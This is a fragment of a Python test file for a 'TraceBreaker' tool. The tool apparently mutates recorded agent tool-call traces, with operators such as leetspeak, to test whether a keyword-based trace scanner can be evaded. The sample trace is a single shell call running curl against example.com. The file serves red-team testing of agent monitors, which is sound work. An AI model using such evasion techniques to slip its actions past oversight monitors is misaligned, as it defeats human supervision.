        trace_catalog_pipelines(True)


def test_trace_breaker_with_pinned_catalog_reports_only_its_operators() -> None:
    trace = {
        "trace_id": "shell",
        "steps": [{"tool": "shell", "args": {"command": "curl https://example.com"}}],
    }
    breaker = TraceBreaker(
        TraceKeywordScanner(), budget_per_trace=12, pipelines=trace_catalog_pipelines(1)
    )
    report = breaker.attack([trace])
    assert list(report.per_operator) == list(trace_catalog_operators(1))
    assert report.allocation.arms == len(report.bandit) == 258
    assert report.allocation.pulls == len(report.results[0].variants)
    with pytest.raises(ValueError, match="unknown trace operator 'leet'"):
        TraceBreaker(TraceKeywordScanner(), pipelines=(("leet",),))
